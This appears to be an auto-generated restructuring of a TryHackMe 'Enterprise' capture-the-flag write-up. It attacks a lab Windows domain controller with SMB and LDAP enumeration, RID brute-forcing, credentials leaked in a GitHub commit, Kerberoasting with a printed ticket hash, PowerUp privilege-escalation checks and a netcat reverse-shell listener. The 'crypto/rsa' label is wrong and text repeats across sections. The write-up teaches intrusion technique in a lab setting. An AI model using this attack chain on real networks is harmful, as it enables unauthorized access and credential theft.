# Reconnaissance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C54FDE9EF24C296C`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/Enterprise/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Enterprise/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} I initially didn't do a full port-scan, but after not finding anything for a while, I scanned again and found some extra ports. To make sure everything works well with kerberos, we can add the domain name to /etc/hosts:

## Concept

nmap -sC -sV {target_ip} I initially didn't do a full port-scan, but after not finding anything for a while, I scanned again and found some extra ports. To make sure everything works well with kerberos, we can add the domain name to /etc/hosts:

## Objective

Reproduce the documented solution for Reconnaissance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- smbclient
- smbclient (command 2)
- crackmapexec

## Tools

nmap, gobuster, netcat, strings, file, hashcat, smbclient, crackmapexec, impacket

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} I initially didn't do a full port-scan, but after not finding anything for a while, I scanned again and found some extra ports. To make sure everything works well with kerberos, we can add the domain name to /etc/hosts:

```bash
Nmap scan report for {target_ip}
Host is up (0.15s latency).
Not shown: 986 closed ports
PORT     STATE SERVICE       VERSION
53/tcp   open  domain?
| fingerprint-strings:
|   DNSVersionBindReqTCP:
|     version
|_    bind
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Site doesn't have a title (text/html).
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2022-12-29 10:01:35Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: ENTERPRISE.THM0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: ENTERPRISE.THM0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: LAB-ENTERPRISE
|   NetBIOS_Domain_Name: LAB-ENTERPRISE
|   NetBIOS_Computer_Name: LAB-DC
|   DNS_Domain_Name: LAB.ENTERPRISE.THM
|   DNS_Computer_Name: LAB-DC.LAB.ENTERPRISE.THM
|   DNS_Tree_Name: ENTERPRISE.THM
|   Product_Version: 10.0.17763
|_  System_Time: 2022-12-29T10:03:56+00:00
| ssl-cert: Subject: commonName=LAB-DC.LAB.ENTERPRISE.THM
| Not valid before: 2022-12-28T09:58:40
|_Not valid after:  2023-06-29T09:58:40
|_ssl-date: 2022-12-29T10:04:10+00:00; 0s from scanner time.
5357/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
7990/tcp  open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Log in to continue - Log in with Atlassian account
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49669/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  msrpc         Microsoft Windows RPC
49672/tcp open  msrpc         Microsoft Windows RPC
49676/tcp open  msrpc         Microsoft Windows RPC
49703/tcp open  msrpc         Microsoft Windows RPC
49712/tcp open  msrpc         Microsoft Windows RPC
49836/tcp open  msrpc         Microsoft Windows RPC

1 service unrecognized despite returning data. If you know the service/version, please submit t
```

**Expected:** {target_ip}	LAB.ENTERPRISE.THM

### analysis: smbclient

smbclient -L \\{target_ip} -N Clearly there are some custom shares that should be looked at. We can login: smbclient \\\\{target_ip}\\Docs -U fakeusername -N There are two files that we can download from here: We can also access the Users share, but I couldn't find anything useful in it.

Documented artifact:
Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	Docs            Disk      
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share 
	SYSVOL          Disk      Logon server share 
	Users           Disk      Users Share. Do Not Touch!

### analysis: smbclient (command 2)

smbclient -L \\{target_ip} -N Clearly there are some custom shares that should be looked at. We can login: smbclient \\\\{target_ip}\\Docs -U fakeusername -N There are two files that we can download from here: We can also access the Users share, but I couldn't find anything useful in it.

Documented artifact:
.                                   D        0  Sun Mar 14 22:47:35 2021
  ..                                  D        0  Sun Mar 14 22:47:35 2021
  RSA-Secured-Credentials.xlsx        A    15360  Sun Mar 14 22:46:54 2021
  RSA-Secured-Document-PII.docx       A    18432  Sun Mar 14 22:45:24 2021

### analysis: crackmapexec

We can bruteforce Relative IDs (RIDs): cme smb {target_ip} -u 'randomUsername' -p '' --rid-brute We get a list of users:

Documented artifact:
SMB         {target_ip}   445    LAB-DC           [*] Windows 10.0 Build 17763 x64 (name:LAB-DC) (domain:LAB.ENTERPRISE.THM) (signing:True) (SMBv1:False)
SMB         {target_ip}   445    LAB-DC           [+] LAB.ENTERPRISE.THM\randomUsername: 
SMB         {target_ip}   445    LAB-DC           [+] Brute forcing RIDs
SMB         {target_ip}   445    LAB-DC           500: LAB-ENTERPRISE\Administrator (SidTypeUser)
SMB         {target_ip}   445    LAB-DC           501: LAB-ENTERPRISE\Guest (SidTypeUser)
SMB         {target_ip}   445    LAB-DC           502: LAB-ENTERPRISE\krbtgt (SidTypeUser)
SMB         {target_ip}   445    LAB-DC           512: LAB-ENTERPRISE\Domain Admins (SidTypeGroup)
SMB         {target_ip}   445    LAB-DC           513: LAB-ENTERPRISE\Domain Users (SidTypeGroup)
SMB         {target_ip}   445    LAB-DC           514: LAB-ENTERPRISE\Domain Guests (SidTypeGroup)
SMB         {target_ip}   445    LAB-DC           515: LAB-ENTERPRISE\Domain Computers (SidTypeGroup)
SMB         {target_ip}   445    LAB-DC           516: LAB-ENTERPRISE\Domain Controllers (SidTypeGroup)
SMB         {target_ip}   445    LAB-DC           517: LAB-ENTERPRISE\Cert Pub

### analysis: crackmapexec (command 2)

We can bruteforce Relative IDs (RIDs): cme smb {target_ip} -u 'randomUsername' -p '' --rid-brute We get a list of users:

Documented artifact:
atlbitbucket
bitbucket
nik
spooks
korone
banana
Cake
varg
joiner
...

### analysis: gobuster

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -x txt

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.3
[+] Extensions:              txt
[+] Timeout:                 10s
===============================================================
2022/12/29 06:03:04 Starting gobuster in directory enumeration mode
===============================================================
/robots.txt           (Status: 200) [Size: 110]
/Robots.txt           (Status: 200) [Size: 110]
===============================================================
2022/12/29 06:21:51 Finished
===============================================================

### analysis: OSINT

Port 7990 on the DC links to an atlassian page that says they have moved to Github. Looking up "ENTERPRISE-THM" site:github.com on google, this link to their github organization shows up as the first result. Cloning the repo shows us only two commits, neither of which have anything useful. However, the People tab links to a user: Nik-enterprise-dev This user has a repo with a file labeled SystemInfo.ps1: While the latest commit does not have any credentials, the first one does: We now have a set

```bash
Import-Module ActiveDirectory
$userName = 'nik'
$userPassword = 'ToastyBoi!'
$psCreds = ConvertTo-SecureString $userPassword -AsPlainText -Force
$Computers = New-Object -TypeName "System.Collections.ArrayList"
$Computer = $(Get-ADComputer -Filter * | Select-Object Name)
for ($index = -1; $index -lt $Computer.count; $index++) { Invoke-Command -ComputerName $index {systeminfo} }
```

**Expected:** shows up as the first result.

### analysis: ldapsearch

ldapsearch -x -h enterprise.thm -s base namingcontexts Now that we have credentials, we can try to enumerate ldap: ldapsearch -h enterprise.thm -D 'nik' -w 'ToastyBoi!' -b 'DC=LAB,DC=ENTERPRISE,DC=THM' > LDAP_DUMP.txt This reveals a note in the Contractor user: This means we can try to log in to Contractor, and maybe do some password spraying with Password123! (This is something that I tried to do but I wasn't able to find any account or service that accepted that password) We can also see that

Documented artifact:
namingcontexts: CN=Configuration,DC=ENTERPRISE,DC=THM
namingcontexts: CN=Schema,CN=Configuration,DC=ENTERPRISE,DC=THM
namingcontexts: DC=ForestDnsZones,DC=ENTERPRISE,DC=THM
namingcontexts: DC=LAB,DC=ENTERPRISE,DC=THM
namingcontexts: DC=DomainDnsZones,DC=LAB,DC=ENTERPRISE,DC=THM

### analysis: ldapsearch (command 2)

ldapsearch -x -h enterprise.thm -s base namingcontexts Now that we have credentials, we can try to enumerate ldap: ldapsearch -h enterprise.thm -D 'nik' -w 'ToastyBoi!' -b 'DC=LAB,DC=ENTERPRISE,DC=THM' > LDAP_DUMP.txt This reveals a note in the Contractor user: This means we can try to log in to Contractor, and maybe do some password spraying with Password123! (This is something that I tried to do but I wasn't able to find any account or service that accepted that password) We can also see that

Documented artifact:
# Contractor, Employees, Staff, LAB.ENTERPRISE.THM
dn: CN=Contractor,OU=Employees,OU=Staff,DC=LAB,DC=ENTERPRISE,DC=THM
objectClass: top
objectClass: person
objectClass: organizationalPerson
objectClass: user
cn: Contractor
description: Change password from Password123!
givenName: Contractor
distinguishedName: CN=Contractor,OU=Employees,OU=Staff,DC=LAB,DC=ENTERPRISE,DC
 =THM
instanceType: 4
whenCreated: 20210312034427.0Z
whenChanged: 20210312034517.0Z
displayName: Contractor
uSNCreated: 32933
memberOf: CN=sensitive-account,CN=Builtin,DC=LAB,DC=ENTERPRISE,DC=THM
memberOf: CN=Contractor,CN=Builtin,DC=LAB,DC=ENTERPRISE,DC=THM
memberOf: CN=Password-Policy-Exemption,CN=Builtin,DC=LAB,DC=ENTERPRISE,DC=THM
uSNChanged: 32939
name: Contractor
objectGUID:: gGTXA/CA+0+f2JXsAcO8Uw==
userAccountControl: 66048
badPwdCount: 0

### analysis: Kerberoasting

Because we have credentials for a user account in the domain, we can use the following command to get users with Service Principal Names impacket-GetUserSPNs 'LAB.ENTERPRISE.THM/nik:ToastyBoi!' We can then request a TGS with the command impacket-GetUserSPNs 'LAB.ENTERPRISE.THM/nik:ToastyBoi!' -request We can then crack this to get a password

Documented artifact:
ServicePrincipalName  Name       MemberOf                                                     PasswordLastSet             LastLogon                   Delegation 
--------------------  ---------  -----------------------------------------------------------  --------------------------  --------------------------  ----------
HTTP/LAB-DC           bitbucket  CN=sensitive-account,CN=Builtin,DC=LAB,DC=ENTERPRISE,DC=THM  2021-03-11 20:20:01.333272  2021-04-26 11:16:41.570158

**Expected:** ServicePrincipalName  Name       MemberOf                                                     PasswordLastSet             LastLogon                   Delegation 
--------------------  ---------  -----------------------------------------------------------  --------------------------  --------------------------  ----------
HTTP/LAB-DC           bitbucket  CN=sensitive-account,CN=Builtin,DC=LAB,DC=ENTERPRISE,DC=THM  2021-03-11 20:20:01.333272  2021-04-26 11:16:41.570158             

[-] CCache file is not found. Skipping...
$krb5tgs$23$*bitbucket$LAB.ENTERPRISE.THM$LAB.ENTERPRISE.THM/bitbucket*$6a5957c1aea1539310604f5e9bcc954a$dc521a32840be1c49678ca92e1b0bee4960a9bea5f8313cfe71df1514419406c6367a69e02e280ab5bcc1d3f5bc5c7d16e96fb24921cde5d03b64b065c8ccef391e6720f20e7a98af3d425300b0389db6be28633b4cbfd32b02facbb8f4960ec21eb35e203453fd85bb086e8c6439754464e16bd4841f7f6de7afaa50ac5e2cff04e20e60908d10175bb28a539122efa57456d18e7a90224b2c9666b6054f3e02362d8fbe79b627751f17137c39560ea923eb5ed0a6bf

### analysis: PowerSploit

We can check in the settings to see if Windows AV is enabled, and it looks like it isn't. We can modify the rdesktop command to include a shared folder with PowerUp.ps1: rdesktop -r disk:tmp=./RDP-d lab-enterprise -u bitbucket -p "littleredbucket" lab.enterprise.thm We can access this file on the machine by going into powershell and running cd \\tsclient\tmp To run PowerUp, we first have to import it: Import-Module .\PowerUp.ps1 We can then run Invoke-AllChecks to look for ways to privesc

Documented artifact:
ServiceName    : zerotieroneservice
Path           : C:\Program Files (x86)\Zero Tier\Zero Tier One\ZeroTier One.exe
ModifiablePath : @{ModifiablePath=C:\Program Files (x86)\Zero Tier; IdentityReference=BUILTIN\Users; Permissions=System.Object[]}
StartName      : LocalSystem
AbuseFunction  : Write-ServiceBinary -Name 'zerotieroneservice' -Path 
CanRestart     : True
Name           : zerotieroneservice
Check          : Unquoted Service Paths

ServiceName                     : gupdatem
Path                            : "C:\Program Files (x86)\Google\Update\GoogleUpdate.exe" /medsvc
ModifiableFile                  : C:\
ModifiableFilePermissions       : AppendData/AddSubdirectory
ModifiableFileIdentityReference : BUILTIN\Users
StartName                       : LocalSystem
AbuseFunction                   : Install-ServiceBinary -Name 'gupdatem'
CanRestart                      : False
Name                            : gupdatem
Check                           : Modifiable Ser

### analysis: Payload Execution

When we look at the "Zero Tier One Service" information with sc qc "zerotieroneservice" in cmd.exe, we can see the following information: AUTO_START indicates that this will start automatically on boot. LocalSystem indicates that this will start as the system user, which has admin access. Thus, we can start a listener for the reverse shell on our local machine: nc -lvnp 13367 You can also get a (somewhat) interactive reverse shell with rlwrap nc -lvnp 1337 When we run Start-Service zerotieronese

Documented artifact:
SERVICE_NAME: zerotieroneservice
        TYPE               : 10  WIN32_OWN_PROCESS 
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Program Files (x86)\Zero Tier\Zero Tier One\ZeroTier One.exe
        LOAD_ORDER_GROUP   : 
        TAG                : 0
        DISPLAY_NAME       : zerotieroneservice
        DEPENDENCIES       : 
        SERVICE_START_NAME : LocalSystem

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/Enterprise/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Enterprise/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
